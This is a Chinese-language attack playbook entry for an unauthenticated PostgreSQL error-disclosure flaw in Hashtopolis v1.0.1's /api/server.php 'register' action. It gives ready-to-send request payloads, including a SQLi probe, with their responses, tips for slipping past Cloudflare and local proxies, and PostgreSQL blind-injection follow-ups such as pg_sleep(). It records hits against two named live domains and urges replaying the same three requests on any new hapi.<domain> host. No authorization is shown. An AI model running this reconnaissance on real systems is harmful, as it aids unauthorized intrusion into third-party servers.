# Hashtopolis v1.0.1 /api/server.php action=register 未鉴权 PDO/PostgreSQL 报错回显

## 原理
`/api/server.php` 的 `register` 动作在控制器内抛出异常后，由路由级 catch 用 `$e->getMessage()`
原样填入 JSON 的 `message` 字段返回（`{"action":"register","response":"ERROR","message":...}`），
未做统一脱敏。把 `voucher` 传成非标量（`{}` 空对象 / 双元素数组）后，PDO 绑定参数个数与
SQL 中占位符数量不符，PostgreSQL 驱动抛出的 SQLSTATE 原生错误被完整回显。

## 前置条件
- 目标为 Hashtopolis v1.0.1（AgentApiApp 路由级 catch），`/api/server.php` 匿名可达
- 后端 PostgreSQL
- 无需任何凭据 / token / Cookie
- 前面可能还有 Go 网关 / 反代：实测两套部署（hapi.nanahae.com、hapi.jpgyl.com）均由前置 Go 网关
  无条件把 `/api/server.php` 转发给 PHP，不做鉴权，因此无需任何会话即可触达数据访问层
- 本机有 TUN / fake-IP / 全局代理时：`curl --noproxy '*'`，python `requests` 用 `trust_env=False`
- 目标经 Cloudflare 时用 `-k`；若回 403 / 17B "error code: 1006"，需换能过 CF 的出口

## 请求 1：空对象 voucher（泄露 DB 引擎）
```
POST /api/server.php HTTP/1.1
Host: <HOST>
Content-Type: application/json

{"action":"register","voucher":{},"name":"n","cpu-only":true}
```
```
HTTP/1.1 200
{"action":"register","response":"ERROR","message":"SQLSTATE[08P01]: <<Unknown error>>: 7 ERROR:  bind message supplies 0 parameters, but prepared statement \"pdo_stmt_00000002\" requires 1"}
```
判读：`08P01` 为 PostgreSQL 协议错误；`prepared statement "pdo_stmt_00000002" requires 1`
坐实后端为 PostgreSQL + PDO 命名占位符，且该查询只有 1 个绑定参数。

## 请求 2：双元素数组 voucher（泄露绑定结构）
```
{"action":"register","voucher":["a","b"],"name":"n"}
```
```
HTTP/1.1 200
{"action":"register","response":"ERROR","message":"SQLSTATE[HY093]: Invalid parameter number: parameter was not defined"}
```
判读：PDO 层报参数个数不匹配，进一步证明走的是参数化绑定而非字符串拼接。

## 请求 3：SQLi 对照（反证不可注入）
```
{"action":"register","voucher":"' OR '1'='1","name":"n"}
```
或（更干净的对照，避免被 WAF 拦）：
```
{"action":"register","voucher":"probe-not-exist","name":"n"}
```
```
HTTP/1.1 200
{"action":"register","response":"ERROR","message":"Provided voucher does not exist."}
```
判读：注入载荷未改变语义，查询仍按“voucher 不存在”处理 ⇒ 参数化绑定，本条不构成 SQL 注入。

## 判据
- HTTP 200 且响应 JSON 的 `message` 中出现 `SQLSTATE[...]` 原文 → 成立。
- `08P01: bind message supplies 0 parameters, but prepared statement "pdo_stmt_00000002" requires 1`
  → 后端 PostgreSQL + PDO 命名预处理；后续任何盲注/读取思路改用 PostgreSQL 方言
  （`current_database()`、`pg_sleep()`、`::int` 等），不要套 MySQL 的 `extractvalue`/`version()`。

## 常见失败原因
- 路径/方法不对：必须 `POST /api/server.php` + `Content-Type: application/json`；打 `/api/v2/*`、GET 或 form-encoded 不进入该分支。
- `voucher` 传 `''` 或 `null` 不会报错：走正常绑定路径，只回 `Provided voucher does not exist.`，不泄露。
- 目标非 Hashtopolis / 新版本 / 生产已关详细错误：`message` 变成通用文案或空，本条失效；改用同族其它面
  （Slim `displayErrorDetails` 的 404 绝对路径泄露、`/ajax/get_subtasks.php` 的 taskWrapperId 存在性 oracle）。
- 前置网关只反代 `/api/v2/*`：`/api/server.php` 回 404 / 网关错误，换同域其它 hapi 前缀实例再试。
- 本机代理改写：未加 `--noproxy '*'` / 未设 `trust_env=False` 时请求被 fake-IP/代理吃掉，表现为 403 或超时，易误判不存在。

## 多实例记录（同代码基线，换域名即可复用）
| 资产 | 发现 | 日期 | 形态 | 结果 |
|---|---|---|---|---|
| https://hapi.nanahae.com | finding 1426 | 2026-11-07 | Cloudflare → Hashtopolis PHP | voucher={} → SQLSTATE[08P01] + pdo_stmt_00000002；["a","b"] → HY093；对照 → Provided voucher does not exist. |
| https://hapi.jpgyl.com | finding 1431 | 2026-11-08 | Cloudflare → 前置 Go 网关 → PHP Hashtopolis v1.0.1 | voucher={} → HTTP 200 / 190B，同上 SQLSTATE[08P01] + 同一 pdo_stmt_00000002；["a","b"] → HTTP 200 / 121B，HY093；对照 voucher="probe-not-exist" → Provided voucher does not exist. |

结论：两实例报错文本与 `pdo_stmt_0000000N` 命名完全一致 ⇒ 同一份 Hashtopolis 1.0.1 代码基线、多个 hapi 前缀实例部署。
遇到新的 `hapi.<domain>` 同族域名时，直接套本条三发即可，无需重新探测。

## 影响
仅信息泄露（low）：确认数据库引擎与 PDO 预处理语句命名/参数绑定结构，为后续路线选择提供精确信息；
不提供数据回读，也不构成 SQL 注入。该入口只用于指纹与信息面，不要再在 voucher 上投入注入/枚举
（voucher 为库内随机值、不可枚举，详见 negative 条目 `hashtopolis-v1.0.1-api-server.php-register-voucher-闸门与-agen`）。